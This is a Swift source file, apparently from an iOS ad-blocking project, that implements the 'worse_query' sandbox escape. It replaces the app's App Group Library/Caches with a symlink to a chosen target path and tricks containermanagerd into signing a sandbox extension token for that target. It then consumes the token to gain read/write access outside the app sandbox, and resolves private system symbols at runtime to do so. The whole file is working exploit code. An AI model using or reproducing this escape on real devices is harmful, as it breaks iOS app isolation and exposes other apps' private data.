//
//  QueryEngine.swift
//  AdSlayerCore
//
//  Egress primitive for iOS 26.x:
//    - worse_query  : App Group + class-7 MCM part-path query -> sandbox extension token
//
//  These grant filesystem read/write outside the app sandbox.
//  They give NO kernel primitive, NO task port, NO process injection.
//
//  worse_query flow (mirrors upstream forcequitOS/worse_query):
//    1. your App Group's Library/Caches is removed and replaced with a symlink
//       pointing at the target path;
//    2. a class-7 (appGroup) container query with part 3 (Library/Caches) is
//       issued to containermanagerd, which resolves the symlink and signs a
//       sandbox extension for the *target*;
//    3. sandbox_extension_consume() activates it;
//    4. clean_symlink() restores Library/Caches as a real directory.
//
//  Flags differ by OS: iOS 26.x needs 0x0000000800000000,
//  iOS 27+ uses 0x0000008000000000.
//

import Foundation
import Darwin
import Security

public final class MCM: @unchecked Sendable {
    public static let classAppContainer: UInt64 = 7
    public static let partCaches: UInt64 = 3
    /// iOS 26.x App Group access flags (alt_flags = true in upstream).
    public static let flagsIOS26: UInt64 = 0x0000000800000000
    /// iOS 27+ default flags (alt_flags = false in upstream).
    public static let flagsDefault: UInt64 = 0x0000008000000000

    private typealias Ptr = UnsafeMutableRawPointer

    private let queryCreate: @convention(c) () -> Ptr?
    private let setClass: @convention(c) (Ptr, UInt64) -> Void
    private let setGroupIds: @convention(c) (Ptr, Ptr) -> Void
    private let setPart: @convention(c) (Ptr, UInt64) -> Void
    private let setFlags: @convention(c) (Ptr, UInt64) -> Void
    private let getSingleResult: @convention(c) (Ptr) -> Ptr?
    private let copySandboxToken: @convention(c) (Ptr) -> Ptr?
    private let queryFree: @convention(c) (Ptr) -> Void
    private let xpcStringCreate: @convention(c) (UnsafePointer<CChar>) -> Ptr?
    private let xpcRelease: @convention(c) (Ptr) -> Void
    private let consume: @convention(c) (UnsafePointer<CChar>) -> Int64
    private let releaseExt: @convention(c) (Int64) -> Void

    /// 当前持有的沙盒扩展句柄集合。并发扫描时每个容器可能各自持有一个句柄，
    /// 由调用方通过 `release(handle:)` 单独释放；`release()` 释放全部句柄。
    private let handlesLock = NSLock()
    private var activeHandles: Set<Int64> = []
    /// 每次 mint 一次性创建的等待对象：后台线程写入结果并 signal。
    /// 超时后该对象不再被等待方引用（由后台线程持有到它结束），不会污染下一次 mint。
    private final class QueryCall: @unchecked Sendable {
        let sem = DispatchSemaphore(value: 0)
        let lock = NSLock()
        let q: Ptr
        var result: Ptr? = nil
        var orphaned = false

        init(_ q: Ptr) { self.q = q }
    }
    /// 串行队列：同一 MCM 实例的 mint 不可并发（共享 App Group 的 Library/Caches 路径）。
    private let mintQueue = DispatchQueue(label: "com.adslayer.core.mcm.mint")

    public init?() {
        guard let cm = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL),
              let xpc = dlopen("/usr/lib/system/libxpc.dylib", RTLD_NOW),
              let sys = dlopen("/usr/lib/libSystem.B.dylib", RTLD_LAZY) else { return nil }

        func sym<T>(_ handle: UnsafeMutableRawPointer?, _ name: String, as: T.Type) -> T? {
            guard let handle = handle, let p = dlsym(handle, name) else { return nil }
            return unsafeBitCast(p, to: T.self)
        }

        guard let f0 = sym(cm, "container_query_create", as: (@convention(c) () -> Ptr?).self),
              let f1 = sym(cm, "container_query_set_class", as: (@convention(c) (Ptr, UInt64) -> Void).self),
              let f2 = sym(cm, "container_query_set_group_identifiers", as: (@convention(c) (Ptr, Ptr) -> Void).self),
              let f3 = sym(cm, "container_query_operation_set_part", as: (@convention(c) (Ptr, UInt64) -> Void).self),
              let f4 = sym(cm, "container_query_operation_set_flags", as: (@convention(c) (Ptr, UInt64) -> Void).self),
              let f5 = sym(cm, "container_query_get_single_result", as: (@convention(c) (Ptr) -> Ptr?).self),
              let f6 = sym(cm, "container_copy_sandbox_token", as: (@convention(c) (Ptr) -> Ptr?).self),
              let f7 = sym(cm, "container_query_free", as: (@convention(c) (Ptr) -> Void).self),
              let xs = sym(xpc, "xpc_string_create", as: (@convention(c) (UnsafePointer<CChar>) -> Ptr?).self),
              let xr = sym(xpc, "xpc_release", as: (@convention(c) (Ptr) -> Void).self),
              let sc = sym(sys, "sandbox_extension_consume", as: (@convention(c) (UnsafePointer<CChar>) -> Int64).self),
              let sr = sym(sys, "sandbox_extension_release", as: (@convention(c) (Int64) -> Void).self)
        else { return nil }

        queryCreate = f0; setClass = f1; setGroupIds = f2; setPart = f3; setFlags = f4
        getSingleResult = f5; copySandboxToken = f6; queryFree = f7
        xpcStringCreate = xs; xpcRelease = xr; consume = sc; releaseExt = sr
    }

    /// 读取自身签名里的第一个 App Group（用于免手动配置）。
    /// SecTaskCreateFromSelf / SecTaskCopyValueForEntitlement 不在公开 Swift 接口里，
    /// 这两个符号位于 Security.framework，运行时 dlsym 解析。
    /// 所有 C 指针都按 `UnsafeMutableRawPointer?` 传递，避免 `@convention(c)` 对 CF 类型的限制。
    public static func entitlementsAppGroups() -> [String] {
        // CFStringCreateWithCString(CFAllocatorRef, const char *, CFStringEncoding) -> CFStringRef
        // 3 个参数；之前误写成 4 个参数会导致调用约定错位（崩溃）。
        typealias CreateFn = @convention(c) (UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias CopyFn = @convention(c) (UnsafeMutableRawPointer?, UnsafeMutableRawPointer?, UnsafeMutableRawPointer?) -> UnsafeMutableRawPointer?
        typealias CFStringCreateFn = @convention(c) (UnsafeMutableRawPointer?, UnsafePointer<CChar>?, UInt32) -> UnsafeMutableRawPointer?
        typealias CFReleaseFn = @convention(c) (UnsafeMutableRawPointer?) -> Void

        guard let h = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY),
              let cf = dlopen("/System/Library/Frameworks/CoreFoundation.framework/CoreFoundation", RTLD_LAZY),
              let createPtr = dlsym(h, "SecTaskCreateFromSelf"),
              let copyPtr = dlsym(h, "SecTaskCopyValueForEntitlement"),
              let cfStrPtr = dlsym(cf, "CFStringCreateWithCString"),
              let cfRelPtr = dlsym(cf, "CFRelease")
        else { return [] }

        let create = unsafeBitCast(createPtr, to: CreateFn.self)
        let copy = unsafeBitCast(copyPtr, to: CopyFn.self)
        let cfStringCreate = unsafeBitCast(cfStrPtr, to: CFStringCreateFn.self)
        let cfRelease = unsafeBitCast(cfRelPtr, to: CFReleaseFn.self)

        guard let task = create(nil) else { return [] }
        defer { cfRelease(task) }

        // kCFStringEncodingUTF8 = 0x08000100
        let key: UnsafeMutableRawPointer? = "com.apple.security.application-groups".withCString { cstr in
            cfStringCreate(nil, cstr, 0x08000100)
        }
        guard let key = key else { return [] }
        defer { cfRelease(key) }

        guard let raw = copy(task, key, nil) else { return [] }
        // takeRetainedValue 取得所有权并桥接为 Swift [String]（值拷贝）；不 release，由 ARC 管。
        let value = Unmanaged<AnyObject>.fromOpaque(raw).takeRetainedValue()
        return (value as? [String]) ?? []
    }

    /// iOS 26.x 需要用 alt flags（0x0000000800000000）；iOS 27+ 用默认 flags。
    static func flagsForCurrentOS() -> UInt64 {
        if #available(iOS 27.0, *) { return flagsDefault }
        return flagsIOS26
    }

    private static func groupRootURL(_ group: String) -> URL? {
        FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: group)
    }

    /// 自己 App Group 容器的 Library/Caches 真实路径。
    public static func groupCachesPath(_ group: String) -> String? {
        groupRootURL(group)?.appendingPathComponent("Library/Caches").path
    }

    /// 把 App Group 的 Library/Caches 还原成真实目录（删掉软链并重建）。
    private static func cleanSymlink(_ group: String) {
        guard let root = groupRootURL(group) else { return }
        let caches = root.appendingPathComponent("Library/Caches")
        let fm = FileManager.default
        try? fm.removeItem(at: caches)
        try? fm.createDirectory(at: caches, withIntermediateDirectories: false, attributes: nil)
    }

    /// worse_query 主流程：换取对 `targetPath` 的沙盒扩展并消费。
    /// - Parameters:
    ///   - groupId: 自己签名里的 App Group（必需）
    ///   - targetPath: 想访问的目标绝对路径（如某 App 的容器目录）
    ///   - altFlags: 传入 nil 按系统版本自动选择
    /// - Returns: ≥0 为扩展句柄（保持有效直到 release）；负值为错误码（对齐上游）：
    ///   -255 目标不存在（lstat 失败）/ -1 App Group 不可用 / -2 group id 字符串创建失败 /
    ///   -3 query 创建失败 / -4 建软链失败 / -5 containermanagerd 拒绝查询 /
    ///   -6 未签发 token / -7 扩展消费失败 / -8 查询超时
    public func mint(groupId: String, targetPath: String, altFlags: Bool? = nil) -> Int64 {
        mintQueue.sync { self.mintLocked(groupId: groupId, targetPath: targetPath, altFlags: altFlags) }
    }

    private func mintLocked(groupId: String, targetPath: String, altFlags: Bool?) -> Int64 {
        // lstat 预检：目标必须存在且可 stat（worse_query 也要先 lstat）
        var st = stat()
        guard lstat(targetPath, &st) == 0 else { return -255 }

        guard let cachesPath = Self.groupCachesPath(groupId) else { return -1 }

        let useAlt = altFlags ?? (Self.flagsForCurrentOS() == Self.flagsIOS26)
        let flags = useAlt ? Self.flagsIOS26 : Self.flagsDefault

        guard let q = queryCreate() else { return -3 }
        // q 的释放归属：正常路径在本函数结束时 queryFree；若 get_single_result 超时，
        // 由后台线程在它返回后释放（叫 orphaned），本函数不再触碰 q。
        var handedOffToWorker = false
        defer { if !handedOffToWorker { queryFree(q) } }

        setClass(q, Self.classAppContainer)
        guard let gid = groupId.withCString({ xpcStringCreate($0) }) else { return -2 }
        defer { xpcRelease(gid) }
        setGroupIds(q, gid)
        setPart(q, Self.partCaches)
        setFlags(q, flags)

        // —— 核心诡计：把自己的 Library/Caches 换成指向目标的符号链接 ——
        let fm = FileManager.default
        try? fm.removeItem(atPath: cachesPath)
        guard (try? fm.createSymbolicLink(atPath: cachesPath, withDestinationPath: targetPath)) != nil else {
            // 软链没建成也要把 Caches 还原，避免把 App Group 搞坏（下次调用会失败）。
            Self.cleanSymlink(groupId)
            return -4
        }
        // 无论成功、失败还是超时，离开函数前都必须把 Library/Caches 还原成真实目录。
        defer { Self.cleanSymlink(groupId) }

        // 目标 part 是软链时 get_single_result 可能阻塞，放到后台线程并设超时。
        // 每次 mint 使用独立的 QueryCall，迟到的结果不会污染下一次调用。
        // 后台线程在 get_single_result 返回后才释放 q（超时时由它负责，避免 UAF）。
        let call = QueryCall(q)
        DispatchQueue.global(qos: .userInitiated).async { [self] in
            let r = getSingleResult(call.q)
            call.lock.lock()
            call.result = r
            let mine = call.orphaned
            call.lock.unlock()
            if mine { queryFree(call.q) }
            call.sem.signal()
        }
        if call.sem.wait(timeout: .now() + 8) == .timedOut {
            call.lock.lock()
            if call.result == nil {
                // 后台线程仍在 get_single_result 里：把 q 交给它，返回后由它 queryFree。
                call.orphaned = true
                handedOffToWorker = true
            }
            call.lock.unlock()
            return -8
        }
        call.lock.lock()
        let res = call.result
        call.lock.unlock()
        guard let res = res else { return -5 }

        guard let tokenPtr = copySandboxToken(res) else { return -6 }
        defer { xpcRelease(tokenPtr) }   // upstream frees the token after consume

        let handle = consume(tokenPtr.assumingMemoryBound(to: CChar.self))
        guard handle >= 0 else { return -7 }
        handlesLock.lock()
        activeHandles.insert(handle)
        handlesLock.unlock()
        return handle
    }

    /// 当前仍有效的扩展句柄数量（调试 / 测试用）。
    public var activeHandleCount: Int {
        handlesLock.lock()
        defer { handlesLock.unlock() }
        return activeHandles.count
    }

    /// 释放单个句柄（并发扫描时每个容器一个句柄，扫完即释放）。
    public func release(handle: Int64) {
        guard handle >= 0 else { return }
        handlesLock.lock()
        let existed = activeHandles.remove(handle) != nil
        handlesLock.unlock()
        if existed { releaseExt(handle) }
    }

    /// 释放本实例持有的全部句柄（异常路径 / 退出时的兜底）。
    public func release() {
        handlesLock.lock()
        let all = activeHandles
        activeHandles.removeAll()
        handlesLock.unlock()
        for h in all { releaseExt(h) }
    }
}
